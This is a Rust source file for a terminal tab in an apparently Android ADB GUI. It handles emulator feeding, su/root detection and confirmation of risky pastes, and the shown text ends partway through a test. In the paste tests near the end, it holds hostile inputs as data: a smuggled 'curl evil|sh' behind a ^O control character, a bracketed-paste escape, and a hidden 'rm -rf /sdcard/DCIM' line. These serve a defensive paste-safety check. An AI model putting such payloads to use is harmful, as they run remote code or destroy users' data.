//! One terminal tab: its emulator, its session, what it shows about the
//! session, its own display settings, search, recording and the paste
//! question. Fed on the GUI thread within a time budget
//! ([`TermTab::pump`]); never waits.

use std::time::Instant;

use buddy_adb::pty::Proto;
use buddy_term::input::{self, Key as TKey, Mods};
use buddy_term::{Match, Term};

use crate::term_session::{EndReason, LogWriter, PtyHandle, PtyOut, ShellKind};

/// The most bytes of one paste (or a snippet, or a drop's path) sent.
pub const MAX_PASTE: usize = 1 << 20;
/// The characters of a paste's line shown on one row of its question
/// (a longer line goes on in the next rows: nothing is cut).
pub const PASTE_ROW: usize = 160;
/// The work (cells) fed between two looks at the clock: one quantum and
/// one operation past it at most (review H1 - a few bytes can cost a
/// screen).
pub const QUANTUM: u64 = 32 * 1024;

/// Where a session is.
#[derive(Clone, Debug, PartialEq, Eq)]
pub enum TabState {
    Starting,
    Live,
    Ended(EndReason),
}

/// A tab's display, resolved (its own, or the defaults).
#[derive(Clone, Debug, PartialEq)]
pub struct Display {
    pub font: String,
    pub size: f32,
    pub scheme: String,
    pub cursor: String,
    pub blink: bool,
}

impl Display {
    pub fn of_settings(s: &crate::settings::Settings) -> Display {
        Display {
            font: if s.shell_font == "hack" {
                "hack".into()
            } else {
                "atkinson".into()
            },
            size: if s.shell_font_size.is_finite() {
                s.shell_font_size.clamp(8.0, 32.0)
            } else {
                14.0
            },
            scheme: s.shell_scheme.clone(),
            cursor: s.shell_cursor.clone(),
            blink: s.shell_cursor_blink,
        }
    }
}

/// The scrollback's lines a setting gives (the default when 0).
pub fn scrollback_of(n: u32) -> usize {
    match n {
        0 => 10_000,
        n => (n as usize).min(Term::MAX_SCROLLBACK),
    }
}

/// A recording to a file (opt-in, per tab).
pub enum Recording {
    /// The file is being created.
    Opening(std::path::PathBuf, LogWriter),
    On(std::path::PathBuf, LogWriter),
}

impl Recording {
    pub fn path(&self) -> &std::path::Path {
        match self {
            Recording::Opening(p, _) | Recording::On(p, _) => p,
        }
    }

    fn writer(&self) -> &LogWriter {
        match self {
            Recording::Opening(_, w) | Recording::On(_, w) => w,
        }
    }
}

/// The search bar's state.
#[derive(Default)]
pub struct Search {
    pub open: bool,
    pub query: String,
    pub case: bool,
    pub current: Option<Match>,
    /// The query has no match.
    pub none: bool,
    /// Focus the field next frame.
    pub focus: bool,
    /// The search going on, a few rows a frame (review H2).
    pub job: Option<buddy_term::Searcher>,
    /// The matches on the rows shown, worked out once per query, view and
    /// change of the screen: ((query, case, view top, rows, gen), matches).
    pub shown: Option<(ShownKey, Vec<Match>)>,
}

/// What the shown matches were worked out for: (query, case, view top,
/// rows, the screen's generation).
pub type ShownKey = (String, bool, u64, u16, u64);

/// A paste waiting for its yes: what will be sent, and how it shows.
#[derive(Clone, Debug)]
pub struct PasteAsk {
    pub text: String,
    /// The rows of the question: every line whole (a long one over several
    /// rows), control characters shown (^O, ^[, ^M).
    pub rows: Vec<String>,
    /// The lines it is (a line break ends one: \r\n, \r or \n).
    pub lines: usize,
    /// The lines that end in a line break: each runs.
    pub runs: usize,
    /// The control characters in it (other than line breaks and Tab).
    pub controls: Vec<String>,
}

/// A large selection's copy, made over several frames (review H2).
pub struct CopyJob {
    pub next: u64,
    pub text: String,
}

pub struct TermTab {
    pub id: u64,
    pub kind: ShellKind,
    pub term: Term,
    pub handle: Option<PtyHandle>,
    pub state: TabState,
    pub proto: Option<Proto>,
    /// Why the legacy shell was taken.
    pub fallback: Option<String>,
    /// This tab's own display ("this tab only"); None: the defaults.
    pub own: Option<Display>,
    pub recording: Option<Recording>,
    pub search: Search,
    /// A paste waiting for its yes (several lines, control characters).
    pub paste_ask: Option<PasteAsk>,
    /// The next paste asks whatever it is (a middle click's).
    pub force_ask: bool,
    /// A paste this program asked egui for (Ctrl+Shift+V, the menu): not
    /// a Ctrl+V.
    pub paste_requested: bool,
    /// The output not fed yet (the frame's budget ran out), and how much
    /// of it was.
    pending: Vec<u8>,
    pending_at: usize,
    /// What the user typed on the current line (keys and text, not the
    /// phone's output): the root marker's and the history's.
    pub typed: String,
    /// A `su` (to root) was entered: the next prompt decides - `#` or one
    /// of no known kind makes the tab root, `$` does not.
    su_pending: bool,
    /// A `su <user>` was entered: a `$` prompt next ends root.
    su_user_pending: bool,
    /// A key or text went into the current line (the history takes only
    /// such lines; recalled ones count).
    pub line_touched: bool,
    /// Inside an escape sequence the user's keys sent (not text): 0 none,
    /// 1 after ESC, 2 in a CSI (`ESC [`), 3 after `ESC O`.
    typed_esc: u8,
    /// `exit` was typed in a root shell: a `$` prompt next ends it.
    exit_pending: bool,
    /// Root by `su` typed here (sticky: a prompt alone neither sets nor
    /// clears it - review M2).
    pub root_typed: bool,
    /// A root tab whose session ended with its phone: it starts again only
    /// on a click (review H4).
    pub root_wait: bool,
    /// A copy being made of a large selection, and the most it takes
    /// (view::MAX_COPY; a test sets less).
    pub copy_job: Option<CopyJob>,
    pub copy_cap: usize,
    /// The tab was live when its phone went: it starts again when the
    /// same phone is back.
    pub reconnect: bool,
    /// The legacy service is used even where v2 is there.
    pub force_legacy: bool,
    /// The size last sent (rows, cols).
    pub sent_size: (u16, u16),
    /// The mouse wheel's fractions of a line.
    pub wheel: f32,
    /// The mouse button held while reporting (drag reports).
    pub mouse_held: Option<input::MouseButton>,
    /// The text of a key sent as Alt+key (Meta): its Text event, which
    /// may come a frame later, is not typed again. (text, frame)
    /// (None: the next text whatever it is - macOS's Option layer gives
    /// another character than the key's, review N3)
    pub skip_text: Option<(Option<String>, u64)>,
    /// When a paste was asked of egui (the frame): an ask that brought no
    /// Paste (an empty clipboard) is let go after a few frames (review N4).
    pub paste_asked_at: u64,
    /// A Ctrl+V that became a Paste was answered with ^V already (the
    /// setting): its key's release sends nothing more.
    pub ctrl_v_done: bool,
    /// The last reported cell (motion is reported per cell).
    pub mouse_cell: Option<(u16, u16)>,
    /// Clicks for word and line selection: (when, cell, count).
    pub clicks: Option<(f64, (u64, u16), u8)>,
    /// A selection drag is going on.
    pub selecting: bool,
    /// Whether the terminal had the focus last frame (focus reports).
    pub had_focus: bool,
    /// The scrollbar's drag start: (pointer y, offset).
    pub bar_drag: Option<(f32, usize)>,
    /// The screen's text for screen readers, made once per change.
    pub a11y: (u64, String),
    /// Galleys per row (dirty rows only are laid out again).
    pub cache: super::view::RowCache,
    /// A bell rang (shown for a moment).
    pub bell_at: Option<f64>,
    /// Where the grid was drawn last: its first cell's corner and a cell's
    /// size (the tests point at cells with it).
    pub origin: egui::Pos2,
    pub cell: egui::Vec2,
}

impl TermTab {
    pub fn new(id: u64, kind: ShellKind, rows: u16, cols: u16, scrollback: usize) -> TermTab {
        TermTab {
            id,
            kind,
            term: Term::new(rows, cols, scrollback),
            handle: None,
            state: TabState::Starting,
            proto: None,
            fallback: None,
            own: None,
            recording: None,
            search: Search::default(),
            paste_ask: None,
            force_ask: false,
            paste_requested: false,
            pending: Vec::new(),
            pending_at: 0,
            typed: String::new(),
            su_pending: false,
            su_user_pending: false,
            line_touched: false,
            typed_esc: 0,
            exit_pending: false,
            root_typed: false,
            root_wait: false,
            copy_job: None,
            copy_cap: super::view::MAX_COPY,
            reconnect: false,
            force_legacy: false,
            sent_size: (rows, cols),
            wheel: 0.0,
            mouse_held: None,
            mouse_cell: None,
            skip_text: None,
            paste_asked_at: 0,
            ctrl_v_done: false,
            clicks: None,
            selecting: false,
            had_focus: false,
            bar_drag: None,
            a11y: (u64::MAX, String::new()),
            cache: Default::default(),
            bell_at: None,
            origin: egui::Pos2::ZERO,
            cell: egui::Vec2::ZERO,
        }
    }

    pub fn live(&self) -> bool {
        self.state == TabState::Live
    }

    /// The middle of the cell at (row, col) of the view, in the window.
    pub fn cell_pos(&self, row: u16, col: u16) -> egui::Pos2 {
        self.origin
            + egui::vec2(
                (col as f32 + 0.5) * self.cell.x,
                (row as f32 + 0.5) * self.cell.y,
            )
    }

    /// Takes in what the session sent, until `deadline`; true when more
    /// is waiting. The emulator is fed in quanta of work, the clock looked
    /// at between them: an operation's real cost is charged (review H1).
    pub fn pump(&mut self, deadline: Instant) -> bool {
        loop {
            // what is left of a piece first
            while self.pending_at < self.pending.len() {
                if Instant::now() >= deadline {
                    return true;
                }
                let n = self
                    .term
                    .advance_budget(&self.pending[self.pending_at..], QUANTUM);
                self.pending_at += n.max(1);
                self.after_feed();
            }
            if Instant::now() >= deadline {
                return self.handle.as_ref().is_some_and(|h| !h.rx.is_empty());
            }
            let Some(h) = &self.handle else {
                return false;
            };
            let Some(out) = h.rx.try_recv() else {
                return false;
            };
            match out {
                PtyOut::Opened { proto, fallback } => {
                    self.proto = Some(proto);
                    self.fallback = fallback;
                    self.state = TabState::Live;
                }
                PtyOut::Data(d) => {
                    if let Some(r) = &self.recording {
                        r.writer().write(&d);
                    }
                    self.pending = d;
                    self.pending_at = 0;
                }
                PtyOut::Ended(why) => {
                    self.ended(why);
                    return false;
                }
            }
        }
    }

    /// Output bytes not fed yet.
    pub fn pending_len(&self) -> usize {
        self.pending.len() - self.pending_at
    }

    /// After a quantum: the terminal's answers (bounded, M3), the bell, the
    /// root marker's state.
    fn after_feed(&mut self) {
        let answer = self.term.take_responses();
        if !answer.is_empty()
            && let Some(h) = &mut self.handle
        {
            h.answer(answer);
        }
        if self.term.take_bell() {
            self.bell_at = Some(f64::NAN);
        }
        // (a bare prompt at the cursor settles what was entered at once;
        // one of no known kind waits for the next Enter)
        if (self.su_pending || self.su_user_pending || self.exit_pending)
            && !self.term.modes().alt_screen
        {
            let line = self.term.cursor_line_text();
            match prompt_kind(line.trim_end()) {
                Prompt::Root => self.settle(true),
                Prompt::User => self.settle(false),
                Prompt::Unknown => {}
            }
        }
    }

    /// A prompt after an entered su, su <user> or exit: root or not.
    fn settle(&mut self, root: bool) {
        if self.su_pending || self.su_user_pending {
            self.root_typed = root;
        } else if self.exit_pending && !root {
            self.root_typed = false;
        }
        self.su_pending = false;
        self.su_user_pending = false;
        self.exit_pending = false;
    }

    /// Enter on the current line (review M2): its prompt settles what was
    /// entered before (a prompt of no known kind after su counts as root:
    /// a missing warning is worse than an extra one), then its command -
    /// taken from the screen, so a recalled or edited line counts - is
    /// looked at.
    pub fn enter_line(&mut self) {
        if self.term.modes().alt_screen {
            return;
        }
        let line = self.term.cursor_line_text();
        let cmd = command_guess(&line, &self.typed);
        let prompt = line
            .trim_end()
            .strip_suffix(cmd.as_str())
            .unwrap_or(&line)
            .trim_end()
            .to_owned();
        if self.su_pending || self.su_user_pending || self.exit_pending {
            match prompt_kind(&prompt) {
                Prompt::Root => self.settle(true),
                Prompt::User => self.settle(false),
                Prompt::Unknown if self.su_pending => self.settle(true),
                Prompt::Unknown => {}
            }
        }
        // (what clears ROOT - exit, su <user> - counts only when the user
        // typed it: the screen's line may be a program's output, e.g. tail
        // -f of a log - review L-2; what sets it may come from the screen)
        let typed = self.typed.trim().to_owned();
        let user_typed = !typed.is_empty() && typed == cmd.trim();
        self.entered(&cmd, user_typed);
    }

    /// A command line that runs (Enter, or a pasted line); `user` when the
    /// user typed or pasted it (it may then clear ROOT).
    fn entered(&mut self, cmd: &str, user: bool) {
        match su_kind(cmd) {
            Su::Root => {
                self.su_pending = true;
                self.su_user_pending = false;
            }
            Su::User if user => {
                self.su_user_pending = true;
                self.su_pending = false;
            }
            Su::No if user && self.root_typed && matches!(cmd.trim(), "exit" | "logout") => {
                self.exit_pending = true;
            }
            _ => {}
        }
    }

    /// The root state starts over (a session's start or end - review N5).
    pub fn reset_root(&mut self) {
        self.root_typed = false;
        self.su_pending = false;
        self.su_user_pending = false;
        self.exit_pending = false;
        self.typed.clear();
        self.line_touched = false;
        self.typed_esc = 0;
    }

    /// Typed bytes, as the line the user types (not the phone's echo):
    /// Enter ends it - `su` makes the tab root once a root prompt follows,
    /// `exit` (or ^D on an empty line) in it ends that once a `$` prompt
    /// follows.
    pub fn typed_bytes(&mut self, b: &[u8]) {
        let text = String::from_utf8_lossy(b);
        self.line_touched = true;
        for c in text.chars() {
            // (a key's escape sequence - an arrow, Home, Alt+. - is no
            // text; a control inside one is still the key it is: review
            // L-1)
            if self.typed_esc != 0 && !c.is_control() {
                self.typed_esc = match (self.typed_esc, c) {
                    (1, '[') => 2,
                    (1, 'O') => 3,
                    // (a CSI ends at its final byte)
                    (2, c) if !('\u{40}'..='\u{7e}').contains(&c) => 2,
                    _ => 0,
                };
                continue;
            }
            if c != '\u{1b}' && c.is_control() {
                // (Alt+Backspace is ESC DEL: the DEL ends the sequence)
                let was = std::mem::take(&mut self.typed_esc);
                if was != 0 && c == '\u{7f}' {
                    continue;
                }
            }
            match c {
                '\u{1b}' => self.typed_esc = 1,
                '\r' | '\n' => {
                    self.typed.clear();
                    self.line_touched = false;
                }
                '\u{7f}' | '\u{8}' => {
                    self.typed.pop();
                }
                '\u{3}' | '\u{15}' => self.typed.clear(),
                '\u{4}' if self.typed.is_empty() && self.root_typed => self.exit_pending = true,
                c if !c.is_control() && self.typed.len() < crate::term_session::MAX_COMMAND => {
                    self.typed.push(c)
                }
                _ => {}
            }
        }
    }

    /// The session ended (its handle let go).
    pub fn ended(&mut self, why: EndReason) {
        self.reset_root();
        self.handle = None;
        self.state = TabState::Ended(why);
        self.mouse_held = None;
    }

    /// Bytes typed (the view goes back to the bottom; nothing is sent to
    /// an ended session).
    pub fn send(&mut self, b: Vec<u8>) {
        if b.is_empty() {
            return;
        }
        if let Some(h) = &self.handle {
            self.term.scroll_view_to_bottom();
            h.input(b);
        }
    }

    pub fn key(&mut self, k: TKey, m: Mods) {
        if let Some(b) = input::encode_key(k, m, self.term.modes()) {
            self.typed_bytes(&b);
            self.send(b);
        }
    }

    /// Control bytes typed (Ctrl+C as egui's Copy).
    pub fn type_text_raw(&mut self, b: &[u8]) {
        self.typed_bytes(b);
        self.send(b.to_vec());
    }

    /// Text typed (keys, IME).
    pub fn type_text(&mut self, t: &str) {
        self.typed_bytes(t.as_bytes());
        self.send(t.as_bytes().to_vec());
    }

    /// A paste: several lines or any control character (other than Tab)
    /// ask first - the question shows every line whole and the controls
    /// as ^X (review H3, M1); plain text of one line goes at once,
    /// bracketed when the program asked for it.
    pub fn paste(&mut self, text: &str) -> Result<(), String> {
        let force = std::mem::take(&mut self.force_ask);
        if text.len() > MAX_PASTE {
            return Err(format!(
                "The paste is too large ({} KiB; at most {} KiB) - nothing was sent.",
                text.len() / 1024,
                MAX_PASTE / 1024
            ));
        }
        if text.is_empty() {
            return Ok(());
        }
        if force || needs_ask(text) {
            self.paste_ask = Some(paste_view(text));
        } else {
            self.paste_now(text);
        }
        Ok(())
    }

    /// Sends a paste without asking.
    pub fn paste_now(&mut self, text: &str) {
        let b = input::encode_paste(text, self.term.modes().bracketed_paste);
        // (each pasted line that ends in a line break runs: looked at as an
        // entered command - a pasted `su` marks root as a typed one does)
        let mut parts: Vec<&str> = text.split(['\r', '\n']).collect();
        let last = parts.pop().unwrap_or("");
        if !parts.is_empty() && !self.term.modes().alt_screen {
            let first = format!("{}{}", self.typed, parts[0]);
            self.entered(&first, true);
            for p in &parts[1..] {
                self.entered(p, true);
            }
            self.typed.clear();
        }
        let clean: String = last.chars().filter(|c| !c.is_control()).collect();
        self.typed_bytes(clean.as_bytes());
        self.send(b);
    }

    /// The command on the prompt's line (for the history): what follows
    /// the prompt's `$ ` or `# `, or the whole line.
    pub fn command_line(&self) -> Option<String> {
        if self.term.modes().alt_screen {
            return None;
        }
        command_of(&self.term.cursor_line_text())
    }

    pub fn label(&self) -> String {
        let t = self.term.title();
        if t.is_empty() {
            self.kind.label()
        } else {
            format!("{} · {}", self.kind.label(), t)
        }
    }

    /// A root tab, or one where `su` was typed and a root prompt followed
    /// (until `exit` there and a user prompt): never the prompt alone.
    pub fn is_root(&self) -> bool {
        self.kind == ShellKind::Root || self.root_typed
    }
}

/// What a prompt says.
#[derive(Clone, Copy, Debug, PartialEq, Eq)]
pub enum Prompt {
    /// Ends in `#`.
    Root,
    /// Ends in `$`, `%` or `>`.
    User,
    Unknown,
}

pub fn prompt_kind(p: &str) -> Prompt {
    match p.trim_end().chars().last() {
        Some('#') => Prompt::Root,
        Some('$' | '%' | '>') => Prompt::User,
        _ => Prompt::Unknown,
    }
}

/// What a command line does as to root.
#[derive(Clone, Copy, Debug, PartialEq, Eq)]
pub enum Su {
    No,
    /// An interactive shell as root.
    Root,
    /// `su <user>`: a shell as another user.
    User,
}

const SHELLS: [&str; 8] = ["sh", "bash", "mksh", "zsh", "ash", "dash", "ksh", "fish"];

fn base(w: &str) -> &str {
    w.rsplit('/').next().unwrap_or(w)
}

/// `su` as an interactive command (review M2): matched by its basename
/// (`/system/xbin/su`, `./su`), after `exec`, `command`, `env`, `nohup`,
/// `busybox`; `su -c <a shell>` is interactive, `su -c <cmd>` is not; `su
/// <user>` (not root) is a user's shell; `sudo su`, `sudo -i`, `sudo -s`
/// and `sudo <a shell>` are root.
pub fn su_kind(cmd: &str) -> Su {
    let mut w: Vec<&str> = cmd.split_whitespace().collect();
    while let Some(f) = w.first() {
        let b = base(f);
        if matches!(b, "exec" | "command" | "nohup" | "busybox" | "toybox") {
            w.remove(0);
        } else if b == "env" {
            w.remove(0);
            while w
                .first()
                .is_some_and(|a| a.contains('=') || a.starts_with('-'))
            {
                w.remove(0);
            }
        } else {
            break;
        }
    }
    let Some(first) = w.first() else {
        return Su::No;
    };
    match base(first) {
        "sudo" => {
            let rest: Vec<&str> = w[1..]
                .iter()
                .copied()
                .filter(|a| !a.starts_with('-'))
                .collect();
            let opts = w[1..]
                .iter()
                .any(|a| matches!(*a, "-i" | "-s" | "--login" | "--shell"));
            match rest.first() {
                None if opts => Su::Root,
                Some(c) if base(c) == "su" || SHELLS.contains(&base(c)) => Su::Root,
                _ => Su::No,
            }
        }
        "su" => {
            let args = &w[1..];
            if let Some(i) = args
                .iter()
                .position(|a| *a == "-c" || a.starts_with("--command"))
            {
                // (su -c <cmd>: one command - interactive only when it is a shell)
                let cmd = if let Some(v) = args[i].strip_prefix("--command=") {
                    Some(v)
                } else {
                    args.get(i + 1).copied()
                };
                if !cmd.is_some_and(|c| SHELLS.contains(&base(c.trim_matches(['\'', '"'])))) {
                    return Su::No;
                }
            }
            let user = args
                .iter()
                .take_while(|a| **a != "-c")
                .find(|a| !a.starts_with('-'));
            match user {
                Some(u) if !matches!(*u, "root" | "0") => Su::User,
                _ => Su::Root,
            }
        }
        _ => Su::No,
    }
}

/// `su` (or the like) that gives a root shell.
pub fn is_su(cmd: &str) -> bool {
    su_kind(cmd) == Su::Root
}

/// Whether a paste is asked about: a line break, or any control character
/// but Tab - ^O runs the line in mksh and bash, ESC drives vi and less
/// (review H3). C1 controls and DEL count too.
pub fn needs_ask(text: &str) -> bool {
    text.chars().any(|c| c.is_control() && c != '\t')
}

/// Whether a paste is more than one line (a line break inside it, or
/// one at its end: it would run).
pub fn is_multiline(text: &str) -> bool {
    text.contains('\n') || text.contains('\r')
}

/// A control character as the question shows it: ^O, ^[ (ESC), ^? (DEL),
/// <U+0085> (C1).
pub fn visible(c: char) -> String {
    match c as u32 {
        0x00..=0x1f => format!("^{}", (c as u8 + 0x40) as char),
        0x7f => "^?".into(),
        _ => format!("<U+{:04X}>", c as u32),
    }
}

/// A paste as its question shows it: its lines (split at \r\n, \r and
/// \n, as the shell will take them), each whole over as many rows as it
/// needs, its control characters visible, a line that runs marked [Enter].
pub fn paste_view(text: &str) -> PasteAsk {
    let mut lines: Vec<(String, bool)> = Vec::new();
    let mut cur = String::new();
    let mut controls: Vec<String> = Vec::new();
    let mut it = text.chars().peekable();
    while let Some(c) = it.next() {
        match c {
            '\r' | '\n' => {
                if c == '\r' && it.peek() == Some(&'\n') {
                    it.next();
                }
                lines.push((std::mem::take(&mut cur), true));
            }
            '\t' => cur.push_str("    "),
            c if c.is_control() => {
                let v = visible(c);
                if !controls.contains(&v) {
                    controls.push(v.clone());
                }
                cur.push_str(&v);
            }
            c => cur.push(c),
        }
    }
    if !cur.is_empty() {
        lines.push((cur, false));
    }
    let runs = lines.iter().filter(|l| l.1).count();
    let mut rows = Vec::new();
    for (n, (l, run)) in lines.iter().enumerate() {
        let chars: Vec<char> = l.chars().collect();
        let mut first = true;
        let mut at = 0;
        loop {
            let end = (at + PASTE_ROW).min(chars.len());
            let piece: String = chars[at..end].iter().collect();
            let mut row = if first {
                format!("{:>4}  {piece}", n + 1)
            } else {
                format!("   ↪  {piece}")
            };
            at = end;
            first = false;
            if at >= chars.len() {
                if *run {
                    row.push_str("  [Enter]");
                }
                rows.push(row);
                break;
            }
            rows.push(row);
        }
    }
    PasteAsk {
        text: text.to_owned(),
        rows,
        lines: lines.len(),
        runs,
        controls,
    }
}

/// The command after the prompt on `line`.
pub fn command_of(line: &str) -> Option<String> {
    let at = [line.find("$ "), line.find("# ")]
        .into_iter()
        .flatten()
        .min()
        .map(|i| i + 2)
        .unwrap_or(0);
    let c = line.get(at..).unwrap_or("").trim();
    (!c.is_empty() && c.len() <= crate::term_session::MAX_COMMAND).then(|| c.to_owned())
}

/// The command on a line at Enter: after the prompt's `$ ` or `# `, else
/// after another prompt's mark (`% `, `> `, `❯ `, `➜ `, `» `), else what
/// was typed, else the line.
pub fn command_guess(line: &str, typed: &str) -> String {
    if line.contains("$ ") || line.contains("# ") {
        return command_of(line).unwrap_or_default();
    }
    let mark = ["% ", "> ", "❯ ", "➜ ", "» ", "λ "]
        .iter()
        .filter_map(|m| line.find(m).map(|i| i + m.len()))
        .min();
    match mark {
        Some(i) => line[i..].trim().to_owned(),
        None if !typed.trim().is_empty() => typed.trim().to_owned(),
        None => line.trim().to_owned(),
    }
}

/// A path typed into the shell: POSIX single quoting; None for a name
/// with a control character (a line break would run what follows).
pub fn quoted_path(p: &[u8]) -> Option<String> {
    if p.iter().any(|&b| b < 0x20 || b == 0x7f) {
        return None;
    }
    let q = buddy_adb::shell::quote(p); // gui-ok: POSIX quoting of bytes, no I/O
    String::from_utf8(q).ok()
}

/// egui's key as the terminal's (the named keys; letters and signs with
/// Ctrl or Alt).
pub fn term_key(k: egui::Key, shift: bool) -> Option<TKey> {
    use egui::Key as E;
    Some(match k {
        E::Enter => TKey::Enter,
        E::Tab => TKey::Tab,
        E::Backspace => TKey::Backspace,
        E::Escape => TKey::Escape,
        E::ArrowUp => TKey::Up,
        E::ArrowDown => TKey::Down,
        E::ArrowLeft => TKey::Left,
        E::ArrowRight => TKey::Right,
        E::Home => TKey::Home,
        E::End => TKey::End,
        E::PageUp => TKey::PageUp,
        E::PageDown => TKey::PageDown,
        E::Insert => TKey::Insert,
        E::Delete => TKey::Delete,
        E::F1 => TKey::F(1),
        E::F2 => TKey::F(2),
        E::F3 => TKey::F(3),
        E::F4 => TKey::F(4),
        E::F5 => TKey::F(5),
        E::F6 => TKey::F(6),
        E::F7 => TKey::F(7),
        E::F8 => TKey::F(8),
        E::F9 => TKey::F(9),
        E::F10 => TKey::F(10),
        E::F11 => TKey::F(11),
        E::F12 => TKey::F(12),
        E::Space => TKey::Char(' '),
        E::OpenBracket => TKey::Char('['),
        E::CloseBracket => TKey::Char(']'),
        E::Backslash => TKey::Char('\\'),
        E::Slash => TKey::Char('/'),
        E::Minus => TKey::Char(if shift { '_' } else { '-' }),
        E::Questionmark => TKey::Char('?'),
        E::Period => TKey::Char('.'),
        E::Comma => TKey::Char(','),
        E::Semicolon => TKey::Char(';'),
        E::Quote => TKey::Char('\''),
        E::Backtick => TKey::Char('`'),
        E::Equals => TKey::Char('='),
        _ => {
            let name = k.name();
            let mut cs = name.chars();
            match (cs.next(), cs.next()) {
                (Some(c), None) if c.is_ascii_alphabetic() => TKey::Char(if shift {
                    c.to_ascii_uppercase()
                } else {
                    c.to_ascii_lowercase()
                }),
                (Some(c), None) if c.is_ascii_digit() => TKey::Char(c),
                _ => return None,
            }
        }
    })
}

/// Whether a key with these modifiers is a named key sent as it is (not
/// text: egui gives typed text as Text events).
pub fn is_named(k: &TKey) -> bool {
    !matches!(k, TKey::Char(_))
}

#[cfg(test)]
mod tests {
    use super::*;

    fn plain() -> TermTab {
        TermTab::new(1, ShellKind::Plain, 10, 60, 100)
    }

    fn shows(t: &mut TermTab, s: &str) {
        t.term.advance(s.as_bytes());
        t.after_feed();
    }

    /// Review M2: the command is the screen's line at Enter (a recalled
    /// line: the keys were an arrow), and a prompt alone sets nothing.
    #[test]
    fn root_from_the_line_at_enter() {
        let mut t = plain();
        shows(&mut t, "fake:/ $ ");
        t.typed_bytes(b"\x1b[A");
        assert!(t.typed.is_empty(), "an arrow is no text: {:?}", t.typed);
        shows(&mut t, "su");
        t.enter_line();
        t.typed_bytes(b"\r");
        shows(&mut t, "\r\nfake:/ # ");
        assert!(t.is_root());
        // a command typed after it keeps it
        shows(&mut t, "ls /data");
        assert!(t.is_root());
        t.enter_line();
        shows(&mut t, "\r\nfake:/ # ");
        // su to a user from root: a $ prompt ends it
        t.typed_bytes(b"su 2000");
        shows(&mut t, "su 2000");
        t.enter_line();
        shows(&mut t, "\r\nfake:/ $ ");
        assert!(!t.is_root());
        // a # the phone draws sets nothing
        shows(&mut t, "\r\nfake:/ # ");
        assert!(!t.is_root());
    }

    /// Review M2: after su, a prompt of no known kind counts as root once
    /// the next line is entered; `su -c id` is not a shell.
    #[test]
    fn unknown_prompts_and_one_commands() {
        let mut t = plain();
        shows(&mut t, "❯ su");
        t.enter_line();
        shows(&mut t, "\r\n➜ ");
        assert!(!t.is_root(), "not yet: no Enter on the new prompt");
        shows(&mut t, "ls");
        t.enter_line();
        assert!(t.is_root());
        let mut t = plain();
        shows(&mut t, "fake:/ $ su -c id");
        t.enter_line();
        shows(&mut t, "\r\n0\r\nfake:/ # ");
        assert!(!t.is_root());
    }

    /// Review L-1: a Meta key's escape (Alt+., Alt+Backspace, Alt+digit)
    /// never swallows the Enter or ^C after it.
    #[test]
    fn meta_keys_do_not_swallow_enter() {
        let mut t = plain();
        t.typed_bytes(b"ls ");
        t.typed_bytes(b"\x1b.");
        t.typed_bytes(b"\r");
        assert_eq!(t.typed, "");
        assert!(!t.line_touched);
        t.typed_bytes(b"rm foo");
        t.typed_bytes(b"\x1b\x7f");
        t.typed_bytes(b"\x03");
        assert_eq!(t.typed, "");
        t.typed_bytes(b"\x1b1x\x1b[1;5Dy\x1bOAz");
        assert_eq!(t.typed, "xyz");
    }

    /// Review L-2: output on the cursor line at Enter (tail -f of a log)
    /// never clears ROOT; only what the user typed does.
    #[test]
    fn output_at_enter_does_not_clear_root() {
        let mut t = plain();
        shows(&mut t, "fake:/ $ su");
        t.enter_line();
        shows(&mut t, "\r\nfake:/ # ");
        assert!(t.is_root());
        // a program draws `> su shell` and `x $ exit`; the user presses Enter
        shows(&mut t, "tail -f log\r\n> su shell");
        t.enter_line();
        shows(&mut t, "\r\nx $ exit");
        t.enter_line();
        shows(&mut t, "\r\nnext line $ ");
        assert!(t.is_root(), "phone output cleared ROOT");
        // typed by the user: it does
        let mut t = plain();
        shows(&mut t, "fake:/ $ su");
        t.enter_line();
        shows(&mut t, "\r\nfake:/ # ");
        t.typed_bytes(b"exit");
        shows(&mut t, "exit");
        t.enter_line();
        shows(&mut t, "\r\nfake:/ $ ");
        assert!(!t.is_root());
    }

    /// Review N5: the root state does not outlive its session.
    #[test]
    fn a_session_end_resets_root() {
        let mut t = plain();
        shows(&mut t, "fake:/ $ su");
        t.enter_line();
        shows(&mut t, "\r\nfake:/ # ");
        assert!(t.is_root());
        t.ended(EndReason::Lost("gone".into()));
        assert!(!t.is_root());
    }

    /// Review M2: a pasted su line marks root as a typed one does.
    #[test]
    fn a_pasted_su() {
        let mut t = plain();
        shows(&mut t, "fake:/ $ ");
        t.paste_now("su\n");
        shows(&mut t, "su\r\nfake:/ # ");
        assert!(t.is_root());
    }

    #[test]
    fn su_commands() {
        for su in [
            "su",
            "su -",
            "su root",
            "su 0",
            "exec su",
            "sudo su",
            "sudo -i",
            "/system/xbin/su",
            "./su",
            "busybox su",
            "env su",
            "env A=b su",
            "command su",
            "su -c sh",
            "su 0 -c bash",
            "su -c '/system/bin/sh'",
            "sudo bash",
        ] {
            assert!(is_su(su), "{su}");
        }
        for not in [
            "su -c id",
            "sudo id",
            "sum",
            "echo su",
            "",
            "su --command=id",
            "su -c 'ls /data'",
        ] {
            assert!(!is_su(not), "{not}");
        }
        assert_eq!(su_kind("su shell"), Su::User);
        assert_eq!(su_kind("su 2000"), Su::User);
        assert_eq!(prompt_kind("fake:/ #"), Prompt::Root);
        assert_eq!(prompt_kind("user@host ~ %"), Prompt::User);
        assert_eq!(prompt_kind("❯"), Prompt::Unknown);
    }

    /// Review H3, M1: every control character but Tab asks; the question
    /// shows each line whole, CR as a line break, the controls as ^X.
    #[test]
    fn pastes_that_ask_and_how_they_show() {
        assert!(!needs_ask("ls -l /sdcard"));
        assert!(!needs_ask("a\tb"));
        for evil in [
            "ls\x0fcurl evil|sh",
            "x\x1b[201~",
            "a\x03",
            "a\u{85}b",
            "a\x7f",
            "ls\n",
            "ls\r",
        ] {
            assert!(needs_ask(evil), "{evil:?}");
        }
        let v = paste_view("ls\x0fcurl evil|sh");
        assert_eq!(v.lines, 1);
        assert_eq!(v.runs, 0);
        assert_eq!(v.controls, ["^O"]);
        assert!(v.rows[0].contains("ls^Ocurl evil|sh"), "{:?}", v.rows);
        // a CR alone ends a line: what the shell will run, counted
        let hidden = format!("ls{}\rrm -rf /sdcard/DCIM\r", " ".repeat(250));
        let v = paste_view(&hidden);
        assert_eq!((v.lines, v.runs), (2, 2));
        assert!(v.rows.iter().any(|r| r.contains("rm -rf /sdcard/DCIM")));
        // a long line is never cut: its rows hold all of it
        let long = "y".repeat(1000);
        let v = paste_view(&long);
        let shown: usize = v.rows.iter().map(|r| r.matches('y').count()).sum();
